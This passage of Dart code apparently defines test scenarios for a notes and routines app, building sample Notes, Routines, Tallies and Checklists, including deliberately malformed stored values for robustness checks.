      store.append(
        PersonSettingKeys.entity,
        '${PersonSettingKeys.quietDayPrefix}2026-1-9',
        PersonSettingKeys.on,
      );
      store.append(
        PersonSettingKeys.entity,
        PersonSettingKeys.quietDay(Day(2026, 1, 10)),
        'Rude',
      );
      store.append(
        PersonSettingKeys.entity,
        PersonSettingKeys.quietDay(Day(2026, 1, 11)),
        '2026-01-11T12:00:00.000Z later',
      );
    },
  ),
  (
    name: 'routine-pauses',
    about:
        'Pauses (obf-1378): a Routine twice a day with Heads-ups paused '
        'until a day and then until a later one, an all-day one paused '
        'until Unpause and unpaused, a weekly one with Heads-ups under '
        'values no app writes, and a Reminder, which is never paused.',
    build: (store) {
      final routines = Routines(store);
      void jump(Duration by) => _tick = _tick.add(by);
      final pills = routines.create(
        'Take the pills',
        Schedule(
          start: Day(2026, 1, 1),
          times: [_at(8), _at(20)],
          rule: Recurrence.parse('FREQ=DAILY'),
        ),
      );
      routines.setHeadsUps(pills.id, [60]);
      final stretch = routines.create(
        'Stretch',
        Schedule(
          start: Day(2026, 1, 5),
          times: [_at(9)],
          rule: Recurrence.parse('FREQ=WEEKLY;BYDAY=MO'),
        ),
      );
      routines.setHeadsUps(stretch.id, [60]);
      final walk = routines.create(
        'Walk',
        Schedule(
          start: Day(2026, 1, 1),
          times: const [],
          rule: Recurrence.parse('FREQ=DAILY'),
        ),
      );
      final dentist = routines.create(
        'Dentist',
        Schedule(start: Day(2026, 1, 7), times: [_at(10)]),
      );
      // Tuesday the 6th, 09:00: the pills until Friday, the walk until
      // Unpause.
      jump(const Duration(days: 4, hours: 22));
      routines.pause(pills.id, _europe, backOn: Day(2026, 1, 9));
      routines.pause(pills.id, _europe, backOn: Day(2026, 1, 9));
      routines.pause(walk.id, _europe);
      try {
        routines.pause(dentist.id, _europe);
      } on ArgumentError {
        // A Reminder is never paused: nothing is written.
      }
      // As no app writes them.
      store.append(
        PersonSettingKeys.entity,
        RoutinePauseKeys.pause(stretch.id),
        '2026-1-12',
      );
      store.append(
        PersonSettingKeys.entity,
        RoutinePauseKeys.pause(stretch.id),
        'Rude',
      );
      // Thursday the 8th, 13:00: the walk unpaused, the pills now until
      // Saturday.
      jump(const Duration(days: 2, hours: 4));
      routines.unpause(walk.id, _europe);
      routines.unpause(walk.id, _europe);
      routines.pause(pills.id, _europe, backOn: Day(2026, 1, 10));
    },
  ),
  (
    name: 'media',
    about:
        'Photos and voice recordings: Notes captured with photos, '
        'recordings or both, with and without text; photos and recordings '
        'added later; a photo whose Exif, ICC and comment are stripped; the '
        'same photo on two Notes kept once; Photo Texts and Transcripts, '
        'empty ones for nothing found; a Note with a Photo Text and one '
        'with an untranscribed recording merged into another; a trashed '
        'Note whose media waits for nothing; a photo from another Device '
        'whose bytes are not here; every text read out going into its '
        'Note\'s text at once under its header, the field left null, an '
        'empty Note getting it as its whole text (obf-1234); a photo '
        'removed, its bytes kept for the other Note showing it, and a '
        'merged Note\'s photo removed, its bytes gone, and a recording '
        'removed, each leaving the text as it is; Notes without words '
        'titled as a photo or as a voice recording, one with an empty '
        'Transcript; a Note merged into that one transcribed again, a '
        'second block added; texts versions before kept beside files, of '
        'a removed photo, recording and file too, moved into their Notes '
        'once, a plain, a formatted and a code Note, an empty text left '
        'as it is, a Note in a format not known here skipped, and a '
        'second move that changes nothing.',
    build: (store) {
      final notes = Notes(store);
      final receipt = notes.capture('', photos: [_photo(1)]);
      notes.setPhotoText(
        receipt.id,
        receipt.photos.single,
        '  RECEIPT\nTotal 12,50  ',
      );
      final voice = notes.capture(
        'Groceries',
        recordings: [_recording(1)],
        nudgeIn: const Duration(minutes: 10),
      );
      notes.setTranscript(
        voice.id,
        voice.recordings.single,
        ' Milk, eggs and bread ',
      );
      notes.addPhoto(voice.id, _photo(1));
      final shed = notes.capture(
        'Shed',
        photos: [_photo(2), _photo(3)],
        recordings: [_recording(2)],
      );
      final key = notes.addPhoto(shed.id, _photo(4));
      notes.addRecording(shed.id, _recording(3));
      notes.setTranscript(shed.id, shed.recordings.single, '');
      notes.setPhotoText(shed.id, shed.photos.first, '');
      final dentist = notes.capture('Dentist');
      final card = notes.capture('', photos: [_photo(5)]);
      notes.setPhotoText(
        card.id,
        card.photos.single,
        'Dr. Müller, Tuesday 9:00',
      );
      notes.merge(card.id, dentist.id);
      final memo = notes.capture('', recordings: [_recording(4)]);
      notes.merge(memo.id, dentist.id);
      final binned = notes.capture(
        'Old flyer',
        photos: [_photo(6)],
        recordings: [_recording(5)],
      );
      notes.trash(binned.id);
      store.append(dentist.id, NoteKeys.photo('ab' * 32), NoteKeys.photoAdded);
      notes.setPhotoText(shed.id, key, 'Spare key under the pot');
      notes.removePhoto(receipt.id, receipt.photos.single);
      notes.removePhoto(card.id, card.photos.single);
      notes.removeRecording(voice.id, voice.recordings.single);
      notes.capture('', photos: [_photo(7)]);
      final hum = notes.capture('', recordings: [_recording(6)]);
      notes.setTranscript(hum.id, hum.recordings.single, '');
      final bike = notes.capture(
        'Bike',
        photos: [_photo(8)],
        recordings: [_recording(7)],
      );
      final frame = bike.photos.single;
      final lock = bike.recordings.single;
      notes.setPhotoText(bike.id, frame, 'Frame no. 4711');
      notes.setTranscript(bike.id, lock, 'Lock code is one two');
      notes.merge(bike.id, hum.id);
      notes.setTranscript(bike.id, lock, 'Lock code 1234');
      final plumber = notes.capture(
        '',
        photos: [_photo(9)],
        recordings: [_recording(8), _recording(9)],
      );
      notes.setPhotoText(plumber.id, plumber.photos.single, 'SALE');
      notes.setTranscript(plumber.id, plumber.recordings.first, '');
      notes.setTranscript(
        plumber.id,
        plumber.recordings.last,
        '\n  Call the plumber  \r\nabout the leak\n',
      );
      final ordered = notes.capture(
        '',
        recordings: [_recording(10), _recording(11)],
      );
      final swapped = notes.capture(
        '',
        recordings: [_recording(11), _recording(10)],
      );
      for (final note in [ordered, swapped]) {
        notes.setTranscript(note.id, ordered.recordings.first, 'Ten');
        notes.setTranscript(note.id, ordered.recordings.last, 'Eleven');
      }
      final ferns = notes.capture('', recordings: [_recording(12)]);
      notes.setTranscript(ferns.id, ferns.recordings.single, 'Water the ferns');
      notes.removeRecording(ferns.id, ferns.recordings.single);
      // Texts versions before obf-1234 kept beside files, moved once.
      final kept = notes.capture(
        'Kept',
        photos: [_photo(63)],
        recordings: [_recording(63)],
      );
      store
        ..append(kept.id, NoteKeys.ocr(kept.photos.single), ' Gate 4 ')
        ..append(
          kept.id,
          NoteKeys.transcript(kept.recordings.single),
          'Meet at gate four',
        )
        ..append(kept.id, NoteKeys.photo(kept.photos.single), null);
      final quiet = notes.capture('', recordings: [_recording(64)]);
      store.append(quiet.id, NoteKeys.transcript(quiet.recordings.single), '');
      final formatted = notes.capture('**Plan**', format: TextFormats.markdown);
      final plan = notes.attachFile(
        formatted.id,
        NewFile(name: 'plan.txt', bytes: _bytesOf('1. *step*')),
      );
      store
        ..append(formatted.id, NoteKeys.fileText(plan), '1. *step*')
        ..append(formatted.id, NoteKeys.file(plan), null);
      final script = notes.capture('echo hi', format: TextFormats.code);
      final shot = notes.addPhoto(script.id, _photo(64));
      store.append(script.id, NoteKeys.ocr(shot), '# done');
      final later = notes.capture('', photos: [_photo(65)]);
      store
        ..append(
          later.id,
          NoteKeys.text,
          '{"format":"later","v":1,"text":"Later"}',
        )
        ..append(later.id, NoteKeys.ocr(later.photos.single), 'Not mine');
      notes.moveExtractedTexts(_europe);
      notes.moveExtractedTexts(_europe);
      store.dropRemovedBlobs();
    },
  ),
  (
    name: 'routines',
    about:
        'Routines and Reminders spawned from Notes and made with their '
        'Note behind the scenes: several times a day with its own Re-nag '
        'and Escalation, all-day weekends, Reminders on the hour the clock '
        'skips and the one it shows twice, every other day, the last of '
        'the month rescheduled to two times, a Re-nag set and cleared, an '
        'unchanged reschedule that writes nothing; Occurrences Done, Done '
        'at a given time and unchecked; a Routine trashed, another trashed '
        'and restored; Notes trashed with their Routines and restored, '
        'trashed without them, and trashed with them for good; Unsorted '
        'Notes for the Nudge; Heads-ups, timed, all-day with an offset of '
        'no whole days, a day back across the switch to summer time, of a '
        'Reminder Done ahead, and as a modified app might write them.',
    build: (store) {
      final notes = Notes(store);
      final routines = Routines(store);
      final pills = notes.capture('Take the pills');
      final medication = routines.spawn(
        pills.id,
        Schedule(
          start: Day(2026, 1, 1),
          times: [_at(20), _at(8), _at(14)],
          rule: Recurrence(frequency: Frequency.daily),
        ),
      );
      routines.setRenag(medication.id, const Duration(minutes: 5));
      routines.setEscalation(medication.id, 3);
      routines.spawn(
        pills.id,
        Schedule(
          start: Day(2026, 3, 1),
          rule: Recurrence.parse('FREQ=MONTHLY;BYDAY=1SU'),
        ),
      );
      final plants = notes.capture(
        'Water the plants',
        nudgeIn: const Duration(minutes: 30),
      );
      final weekends = Schedule(
        start: Day(2026, 1, 3),
        rule: Recurrence.parse('FREQ=WEEKLY;BYDAY=SA,SU'),
      );
      final weekend = routines.spawn(plants.id, weekends);
      routines.reschedule(weekend.id, weekends);
      final dentist = notes.capture('Dentist');
      final skippedHour = routines.spawn(
        dentist.id,
        Schedule(start: Day(2026, 3, 29), times: [_at(2, 30)]),
      );
      routines.spawn(
        dentist.id,
        Schedule(start: Day(2026, 10, 25), times: [_at(2, 30)]),
      );
      final night = routines.create(
        '  Night meds  ',
        Schedule(
          start: Day(2026, 1, 1),
          times: [_at(23)],
          rule: Recurrence.parse('FREQ=DAILY;INTERVAL=2'),
        ),
      );
      routines.setRenag(night.id, const Duration(minutes: 15));
      routines.setRenag(night.id, null);
      final monthEnd = Recurrence.parse('FREQ=MONTHLY;BYMONTHDAY=-1');
      final rent = routines.create(
        'Pay the rent',
        Schedule(start: Day(2026, 1, 31), times: [_at(9)], rule: monthEnd),
      );
      routines.reschedule(
        rent.id,
        Schedule(
          start: Day(2026, 1, 31),
          times: [_at(9), _at(18)],
          rule: monthEnd,
        ),
      );
      routines.markDone(medication.id, Occurrence(Day(2026, 3, 28), _at(8)));
      routines.markDone(
        medication.id,
        Occurrence(Day(2026, 3, 28), _at(14)),
        at: DateTime.utc(2026, 3, 28, 15),
      );
      routines.markDone(medication.id, Occurrence(Day(2026, 3, 29), _at(8)));
      routines.unmarkDone(medication.id, Occurrence(Day(2026, 3, 29), _at(8)));
      routines.markDone(weekend.id, Occurrence(Day(2026, 10, 24)));
      final habit = routines.create(
        'Old habit',
        Schedule(
          start: Day(2026, 1, 1),
          rule: Recurrence(frequency: Frequency.daily),
        ),
      );
      routines.trash(habit.id);
      final stretch = routines.create(
        'Stretch',
        Schedule(
          start: Day(2026, 1, 2),
          times: [_at(7, 30)],
          rule: Recurrence.parse('FREQ=WEEKLY;INTERVAL=2;BYDAY=MO,TH;WKST=SU'),
        ),
      );
      routines.trash(stretch.id);
      routines.restore(stretch.id);
      final walk = notes.capture('Walk the dog');
      routines.spawn(
        walk.id,
        Schedule(
          start: Day(2026, 1, 1),
          times: [_at(7)],
          rule: Recurrence(frequency: Frequency.daily),
        ),
      );
      routines.trashNote(walk.id);
      routines.restoreNote(walk.id);
      final flyer = notes.capture('Flyer for the fair');
      routines.spawn(
        flyer.id,
        Schedule(start: Day(2026, 4, 1), times: [_at(10)]),
      );
      // Left behind as "Delete only the Note" did before #262.
      routines.store.batch(() => notes.trash(flyer.id));
      final car = notes.capture('Car inspection');
      routines.spawn(car.id, Schedule(start: Day(2026, 5, 1)));
      routines.trashNote(car.id);
      notes.capture('Unsorted thought', nudgeIn: const Duration(minutes: 10));
      notes.capture('Another thought');
      // Heads-ups (obf-1046): the medication's, one snoozed in a check;
      // the weekends' in whole days only; the Reminder's on the hour the
      // clock skips; a day back across the switch to summer time; those
      // of a Reminder Done ahead; and as a modified app might write them.
      // The new Reminders lie in spring, away from the autumn days the
      // desktop's tests ring this log on.
      routines.setHeadsUps(medication.id, [1440, 20]);
      routines.setHeadsUps(weekend.id, [30, 1440, 2880]);
      routines.setHeadsUps(skippedHour.id, [20, 60]);
      final train = routines.create(
        'Night train',
        Schedule(start: Day(2026, 3, 29), times: [_at(23)]),
      );
      routines.setHeadsUps(train.id, [1440]);
      final haircut = routines.create(
        'Haircut',
        Schedule(start: Day(2026, 4, 2), times: [_at(9)]),
      );
      routines.setHeadsUps(haircut.id, [2880, 1440]);
      routines.markDone(haircut.id, Occurrence(Day(2026, 4, 2), _at(9)));
      store.append(
        HeadsUpKeys.of(night.id),
        HeadsUpKeys.headsUps,
        '0020,abc,15,+5, 5,43201,1440,15,-3,',
      );
    },
  ),
  (
    name: 'frogs',
    about:
        'Frogs spawned from Notes, one Note asked twice; today\'s pick, '
        'asked for again, "Another one", a Frog eaten and uneaten and '
        'eaten at a given time; the next days\' picks, a Frog trashed from '
        'one and replaced in its place, restored, and one whose Note went '
        'to the trash; an Unsorted Note beside them.',
    build: (store) {
      final notes = Notes(store);
      final frogs = Frogs(store);
      final cupboard = frogs.spawn(notes.capture('Clean out the cupboard').id);
      final windows = frogs.spawn(notes.capture('Wash the windows').id);
      frogs.spawn(notes.capture('Sort out the old DVDs').id);
      final gate = notes.capture('Fix the gate');
      frogs.spawn(gate.id);
      frogs.spawn(gate.id);
      final shed = frogs.spawn(notes.capture('Paint the shed').id);
      frogs.pickToday(_frogDay(0));
      frogs.pickToday(_frogDay(0));
      frogs.another(_frogDay(0), cupboard.id);
      frogs.markDone(windows.id);
      frogs.pickToday(_frogDay(0));
      frogs.unmarkDone(windows.id);
      frogs.markDone(windows.id, at: DateTime.utc(2026, 1, 1, 18));
      frogs.pickToday(_frogDay(1));
      frogs.trash(shed.id);
      frogs.pickToday(_frogDay(1));
      frogs.restore(shed.id);
      notes.trash(gate.id);
      frogs.pickToday(_frogDay(2));
      notes.capture('Unsorted thought');
    },
  ),
  (
    name: 'tallies',
    about:
        'Tallies made from Notes: fields with known and typed units, '
        'targets given in imperial, rules by default and chosen; entries '
        'with targets, values and text lines, at given times around '
        'midnight in Central Europe and after the clock held, one changed, '
        'one removed and one removed and restored; fields renamed, given '
        'another unit of their kind, their target taken away, their rule '
        'changed, hidden and hidden and restored; a Tally merged into '
        'another Note and recorded in there; a Tally in the trash; '
        'multipliers as #200 wrote them, read as sets (#264): one '
        'multiplying a field, with entries of whole, fractional, negative '
        'and rounded counts and one without the multiplier, one of them '
        'changed with its sets, one whose multiplied field is hidden, one '
        'on the Note a Tally was merged into multiplying a field of the '
        'merged one, the Tally switched out of sets, and settings no app '
        'writes: one naming a multiplier, one itself; a Tally counting in '
        'sets (#264) with a Check field and weekly bars, entries with sets, '
        'one set holding nothing, one changed with fewer sets, one only '
        'ticked, set keys no app writes and a bar length nobody knows, '
        'switched on as an older app does and so read as its newest entry; '
        'a Tally of three sets (obf-1159) with an entry of two, one switched '
        'on with a number no app writes, read as its newest entry, and one '
        'of four sets an older app switched off; an Unsorted Note beside '
        'them; then two "Met with" Tallies of one Check field (obf-1203), '
        'one in German, the first with ticks back-dated, two on one day, '
        'one at 00:30 on New Year\'s Day in Central Europe, one after most '
        'moments read, a line alone, one removed, one a modified app made 0 '
        'and one it made 2; a Tally merged into a Note without words, as a '
        'version before obf-1236 merged any Kinds, which makes that Note a '
        'Tally titled by its kind (obf-1389).',
    build: (store) {
      final notes = Notes(store);
      final tallies = Tallies(store);
      final gym = notes.capture('Gym').id;
      final reps = tallies.addField(
        gym,
        name: 'Push-ups',
        unit: 'times',
        target: 20,
      );
      final bench = tallies.addField(
        gym,
        name: 'Bench press',
        unit: 'kg',
        target: TallyUnits.toBase(135, 'kg', UnitSystem.imperial),
      );
      final run = tallies.addField(
        gym,
        name: 'Run',
        unit: 'km',
        rule: TallyRule.max,
      );
      final wall = tallies.addField(
        gym,
        name: 'Wall sit',
        unit: 'min',
        target: 60,
      );
      final temp = tallies.addField(gym, name: 'Water', unit: '°C');
      tallies.add(
        gym,
        values: {reps: 20, bench: 60},
        line: 'Morning',
        at: DateTime.utc(2025, 12, 29, 7),
      );
      tallies.add(
        gym,
        values: {
          reps: 15,
          bench: 62.5,
          run: TallyUnits.toBase(3.1, 'km', UnitSystem.imperial),
          temp: TallyUnits.toBase(-4.5, '°C', UnitSystem.metric),
        },
        at: DateTime.utc(2025, 12, 31, 23, 30),
      );
      tallies.add(gym, values: tallies.byNote(gym)!.targets);
      final evening = tallies.add(
        gym,
        values: {reps: 30, run: 4000},
        line: 'Evening with Tom',
        at: DateTime.utc(2026, 1, 1, 22, 59),
      );
      tallies.editEntry(
        evening.id,
        values: {reps: 25, run: null, wall: 45},
        line: 'Evening',
        at: DateTime.utc(2026, 1, 1, 23, 1),
      );
      tallies.editEntry(evening.id, values: {reps: 25}, line: 'Evening');
      tallies.trashEntry(tallies.add(gym, values: {reps: 999}).id);
      final back = tallies.add(gym, values: {reps: 5}, line: 'Stairs');
      tallies.trashEntry(back.id);
      tallies.restoreEntry(back.id);
      tallies.add(
        gym,
        values: {reps: 40},
        line: 'Planned',
        at: DateTime.utc(2026, 1, 10, 8),
      );
      tallies.renameField(gym, reps, 'Push-ups');
      tallies.renameField(gym, reps, 'Press-ups');
      tallies.setUnit(gym, bench, 'g');
      tallies.setTarget(gym, wall, null);
      tallies.setRule(gym, run, TallyRule.sum);
      tallies.hideField(gym, temp);
      tallies.hideField(gym, wall);
      tallies.restoreField(gym, wall);
      final reading = notes.capture('Reading').id;
      final pages = tallies.addField(reading, name: 'Pages', unit: 'pages');
      tallies.add(
        reading,
        values: {pages: 12},
        at: DateTime.utc(2025, 11, 30, 21),
      );
      final evenings = notes.capture('Evenings').id;
      // As a version before obf-1236 merged any Kinds.
      store.append(reading, NoteKeys.merged, evenings);
      tallies.add(evenings, values: {pages: 8}, line: 'Novel');
      // As #200 wrote a multiplier.
      final sets = tallies.addField(gym, name: 'Sets');
      store.append(gym, TallyKeys.field(sets, TallyKeys.multiplies), reps);
      final legacy = tallies.add(
        gym,
        values: {reps: 10, sets: 3},
        line: 'Sets',
      );
      tallies.add(gym, values: {reps: 2.5, sets: 1.5});
      tallies.add(gym, values: {reps: -3, sets: 0.5});
      tallies.add(gym, values: {reps: 0.000003, sets: 0.5});
      tallies.add(gym, values: {sets: 4});
      final laps = tallies.addField(gym, name: 'Laps', unit: 'laps');
      store.append(gym, TallyKeys.field(laps, TallyKeys.multiplies), run);
      tallies.add(gym, values: {run: 400, laps: 2});
      tallies.editEntry(
        legacy.id,
        more: [
          {reps: 10},
          {reps: 8},
        ],
      );
      tallies.hideField(gym, run);
      final odd = tallies.addField(gym, name: 'Rounds');
      store.append(gym, TallyKeys.field(odd, TallyKeys.multiplies), sets);
      final self = tallies.addField(gym, name: 'Self');
      store.append(gym, TallyKeys.field(self, TallyKeys.multiplies), self);
      final books = tallies.addField(evenings, name: 'Books');
      store.append(
        evenings,
        TallyKeys.field(books, TallyKeys.multiplies),
        pages,
      );
      tallies.add(evenings, values: {pages: 8, books: 2});
      // As an older app switches it (#264).
      store.append(gym, TallyKeys.sets, 'false');
      store.append(evenings, TallyKeys.bar, 'fortnight');
      store.append(reading, TallyKeys.bar, 'year');
      final press = notes.capture('Bench').id;
      final weight = tallies.addField(
        press,
        name: 'Weight',
        unit: 'kg',
        rule: TallyRule.max,
      );
      final times = tallies.addField(press, name: 'Reps', target: 30);
      final warm = tallies.addField(
        press,
        name: 'Warmed up',
        target: 2,
        check: true,
      );
      // As an older app switches it: as many sets as the newest entry
      // holds (obf-1159).
      store.append(press, TallyKeys.sets, 'true');
      tallies.setBar(press, TallyPeriod.week);
      final heavy = tallies.add(
        press,
        values: {weight: 60, times: 10, warm: 1},
        more: [
          {weight: 65, times: 8},
          {},
          {weight: 65, times: 6},
        ],
        line: 'Heavy',
        at: DateTime.utc(2025, 12, 30, 18),
      );
      tallies.add(
        press,
        values: {weight: 50, times: 12},
        at: DateTime.utc(2026, 1, 2, 18),
      );
      tallies.add(press, values: {warm: 1});
      tallies.editEntry(
        heavy.id,
        values: {times: 9},
        more: [
          {weight: 70, times: 5},
        ],
      );
      // As a modified app would.
      final light = tallies.add(press, values: {weight: 40, times: 15});
      store.append(light.id, 'v02:$times', '1');
      store.append(light.id, 'v1:$times', '2');
      store.append(light.id, 'v5:$times', '4');
      store.append(light.id, TallyKeys.setValue(2, warm), '1');
      final rows = notes.capture('Rows').id;
      final pulls = tallies.addField(rows, name: 'Pulls', target: 12);
      tallies.setSets(rows, 3);
      tallies.add(
        rows,
        values: {pulls: 12},
        more: [
          {pulls: 10},
        ],
        at: DateTime.utc(2026, 1, 3, 18),
      );
      final dips = notes.capture('Dips').id;
      final dipped = tallies.addField(dips, name: 'Dips');
      store.append(dips, TallyKeys.sets, 'true');
      // As a modified app would: no number, read as the newest entry.
      store.append(dips, TallyKeys.setCount, '03');
      tallies.add(
        dips,
        values: {dipped: 10},
        more: [
          {dipped: 8},
          {dipped: 6},
        ],
      );
      final chins = notes.capture('Chins').id;
      tallies.addField(chins, name: 'Chins');
      tallies.setSets(chins, 4);
      // An older app switches it off: the number no longer counts.
      store.append(chins, TallyKeys.sets, 'false');
      final steps = notes.capture('Steps').id;
      final count = tallies.addField(steps, name: 'Steps', unit: 'steps');
      tallies.add(steps, values: {count: 8000});
      notes.trash(steps);
      notes.capture('Unsorted thought');
      // "Met with" (obf-1203): ticks back-dated, two on one day, one at
      // 00:30 on New Year's Day in Central Europe, one after most held
      // moments, a line alone, one removed, one a modified app made 0
      // and one it made 2.
      final anna = tallies.makeMetWith(
        ' Anna ',
        prefix: 'Met with ',
        check: ' Met ',
      );
      final met = tallies.byNote(anna)!.fields.single.id;
      for (final at in [
        DateTime.utc(2025, 11, 30, 12),
        DateTime.utc(2025, 12, 30, 18),
        DateTime.utc(2025, 12, 31, 23, 30),
        DateTime.utc(2026, 1, 2, 8),
        DateTime.utc(2026, 1, 2, 20),
        DateTime.utc(2026, 3, 1, 9),
      ]) {
        tallies.add(anna, values: {met: 1}, at: at);
      }
      tallies.add(anna, line: 'Coffee', at: DateTime.utc(2026, 1, 3, 9));
      final gone = tallies.add(
        anna,
        values: {met: 1},
        at: DateTime.utc(2026, 1, 3, 10),
      );
      tallies.trashEntry(gone.id);
      final zero = tallies.add(
        anna,
        values: {met: 1},
        at: DateTime.utc(2026, 1, 4, 10),
      );
      store.append(zero.id, TallyKeys.value(met), '0');
      final two = tallies.add(
        anna,
        values: {met: 1},
        at: DateTime.utc(2026, 1, 5, 10),
      );
      store.append(two.id, TallyKeys.value(met), '2');
      tallies.makeMetWith('Ben', prefix: 'Treffen mit', check: 'Getroffen');
      // As a version before obf-1236 merged any Kinds (obf-1389).
      final host = notes.capture('').id;
      final lapsNote = notes.capture('Laps').id;
      tallies.addField(lapsNote, name: 'Laps');
      store.append(lapsNote, NoteKeys.merged, host);
    },
  ),
  (
    name: 'checklists',
    about:
        'Checklists made from Notes: lines split at every line break, blank '
        'ones skipped, indented ones under the line above at two levels at '
        'most, marked ones checked; a Line of a group checked until its '
        'parent shows checked, one unchecked again, a parent checked with '
        'its group; Lines added at the end, at the top and into a group, '
        'renamed, moved into a group and with their group to the end, '
        'indented and back, a parent deleted with its group brought up, '
        'one deleted and restored, and one placed by a key no app writes; '
        '"Uncheck all", back to a plain Note and made again; an Unsorted '
        'Note beside them; then typed text made a Checklist, every line a '
        'Line, and one under a Markdown heading, its Name (#309).',
    build: (store) {
      final notes = Notes(store);
      final lists = Checklists(store);
      String line(String note, String text) =>
          lists.byNote(note)!.lines.firstWhere((l) => l.text == text).id;
      final trip = notes
          .capture(
            'Packing\r\nSocks\n  Blue\n\tRed\n\n✓ Passport\r   \nTent\n  ✓ Pegs',
          )
          .id;
      lists.make(trip);
      lists.check(line(trip, 'Blue'));
      lists.check(line(trip, 'Red'));
      lists.uncheck(line(trip, 'Blue'));
      lists.check(line(trip, 'Tent'));
      lists.add(trip, 'Torch');
      lists.add(trip, 'Map', at: 0);
      lists.add(trip, 'Green', at: 3, indent: true);
      lists.rename(line(trip, 'Red'), 'Red socks');
      lists.move(line(trip, 'Torch'), before: line(trip, 'Pegs'));
      lists.move(line(trip, 'Socks'));
      lists.indent(line(trip, 'Passport'));
      lists.indent(line(trip, 'Passport'), under: false);
      lists.delete(line(trip, 'Tent'));
      final passport = line(trip, 'Passport');
      lists.delete(passport);
      lists.restore(passport);
      final odd = 'line:${'f' * 32}';
      store.append(odd, ChecklistKeys.type, ChecklistKeys.typeLine);
      store.append(odd, ChecklistKeys.note, trip);
      store.append(odd, ChecklistKeys.made, lists.byNote(trip)!.making);
      store.append(odd, ChecklistKeys.text, StoredText.plain('Odd').encode());
      store.append(odd, ChecklistKeys.order, 'é');
      lists.add(trip, 'Last');
      final shop = notes.capture('Shop\nOat milk\nEggs\n  Free range').id;
      lists.make(shop);
      lists.check(line(shop, 'Oat milk'));
      lists.check(line(shop, 'Eggs'));
      lists.uncheckAll(shop);
      lists.check(line(shop, 'Free range'));
      lists.toPlain(shop);
      lists.make(shop);
      notes.capture('Unsorted thought\nwith a second line');
      // Typed text made a Checklist (#309): every line a Line, unless the
      // first looks like a heading.
      final typed = notes.capture('Socks\n  Blue\n✓ Passport').id;
      lists.makeFromText(typed);
      final weekly = notes.capture('# Weekly\nTowel').id;
      lists.makeFromText(weekly);
    },
  ),
  (
    name: 'checklist-routines',
    about:
        'Checklists with a Routine or Reminder: Lines checked for an '
        'Occurrence until it is Done, a group by its last Line, a parent '
        'checked with its group and a Line of it unchecked again, "Uncheck '
        'all" for one Occurrence, another checked off by hand, a Line added '
        'after one was Done and one deleted, a Reminder Done from its Lines, '
        'a Checklist back to a plain Note and made again, a Line checked on '
        'its own, checks no app writes and a Checklist without Lines; a plain '
        'Routine and an Unsorted Note beside them.',
    build: (store) {
      final notes = Notes(store);
      final lists = Checklists(store);
      final routines = Routines(store);
      String line(String note, String text) =>
          lists.byNote(note)!.lines.firstWhere((l) => l.text == text).id;
      RoutineOccurrence at(String routine, int day, [ClockTime? time]) =>
          (routineId: routine, occurrence: Occurrence(Day(2026, 1, day), time));
      Schedule daily([List<ClockTime> times = const []]) => Schedule(
        start: Day(2026, 1, 1),
        times: times,
        rule: Recurrence(frequency: Frequency.daily),
      );
      final gym = notes
          .capture('Gym bag\nTowel\nShoes\n  Laces\n  Socks\nBottle')
          .id;
      lists.make(gym);
      lists.check(line(gym, 'Towel'));
      final bag = routines.spawn(gym, daily([_at(7), _at(18)])).id;
      final first = at(bag, 1, _at(7));
      lists.check(line(gym, 'Towel'), on: first);
      lists.check(line(gym, 'Laces'), on: first);
      lists.check(line(gym, 'Socks'), on: first);
      lists.check(line(gym, 'Bottle'), on: first);
      final second = at(bag, 1, _at(18));
      lists.check(line(gym, 'Shoes'), on: second);
      lists.uncheck(line(gym, 'Socks'), on: second);
      final third = at(bag, 2, _at(7));
      lists.check(line(gym, 'Towel'), on: third);
      lists.uncheckAll(gym, on: third);
      routines.markDone(bag, Occurrence(Day(2026, 1, 2), _at(18)));
      lists.add(gym, 'Lock');
      lists.delete(line(gym, 'Bottle'));
      final passport = notes.capture('Passport\nPhoto\nForm').id;
      lists.make(passport);
      final office = routines.spawn(passport, Schedule(start: Day(2026, 1, 3)));
      lists.check(line(passport, 'Photo'), on: at(office.id, 3));
      lists.check(line(passport, 'Form'), on: at(office.id, 3));
      final tidy = notes.capture('Tidy\nDesk\nBin').id;
      lists.make(tidy);
      final chores = routines.spawn(tidy, daily()).id;
      lists.check(line(tidy, 'Desk'), on: at(chores, 1));
      lists.check(line(tidy, 'Bin'), on: at(chores, 1));
      lists.toPlain(tidy);
      lists.make(tidy);
      lists.check(line(tidy, 'Bin'), on: at(chores, 2));
      // As a modified app would.
      final key = Occurrence(Day(2026, 1, 2)).key;
      for (final field in [
        '${ChecklistKeys.checkPrefix}$key',
        '${ChecklistKeys.checkPrefix}2026-1-2@${line(tidy, 'Desk')}',
        '${ChecklistKeys.checkPrefix}$key@note:x',
        ChecklistKeys.checkFor(
          Occurrence(Day(2026, 1, 2)),
          line(passport, 'Photo'),
        ),
      ]) {
        store.append(chores, field, '2026-01-02T09:00:00.000Z');
      }
      final empty = notes.capture('Empty').id;
      lists.make(empty);
      final idle = routines.spawn(empty, daily()).id;
      store.append(
        idle,
        ChecklistKeys.checkFor(Occurrence(Day(2026, 1, 1)), 'line:none'),
        '2026-01-01T09:00:00.000Z',
      );
      routines.create('Walk the dog', daily([_at(8)]));
      notes.capture('Unsorted thought');
    },
  ),
  (
    name: 'checklist-agenda',
    about:
        'Checklists on the Agenda (#143, #219): one with open Lines and a '
        'group, one switched off, one switched off and on again, one with '
        'every Line checked, one without Lines, one with a Routine and one '
        'whose Reminder went to the trash, one in the trash and one merged '
        'into a Note; one shown as its count, one shown as its count with '
        'every Line checked, one shown as its count and then each Line '
        'again; choices no app writes; a plain Note beside them.',
    build: (store) {
      final notes = Notes(store);
      final lists = Checklists(store);
      final routines = Routines(store);
      String make(String text) {
        final id = notes.capture(text).id;
        lists.make(id);
        return id;
      }

      String line(String note, String text) =>
          lists.byNote(note)!.lines.firstWhere((l) => l.text == text).id;
      final trip = make('Before the trip\nTent\nTorch\n  Batteries\nMap');
      lists.check(line(trip, 'Batteries'));
      lists.check(line(trip, 'Map'));
      final someday = make('Someday\nPaint the shed');
      lists.setOnAgenda(someday, ListOnAgenda.off);
      final garden = make('Garden\nRake\nSeeds');
      lists.setOnAgenda(garden, ListOnAgenda.off);
      lists.setOnAgenda(garden, ListOnAgenda.lines);
      make('Done\n✓ All of it');
      make('Title only');
      final gym = make('Gym bag\nTowel');
      routines.spawn(
        gym,
        Schedule(
          start: Day(2026, 1, 1),
          times: [_at(7)],
          rule: Recurrence(frequency: Frequency.daily),
        ),
      );
      final tidy = make('Tidy\nDesk');
      routines.trash(routines.spawn(tidy, Schedule(start: Day(2026, 1, 2))).id);
      final old = make('Old list\nBox');
      notes.trash(old);
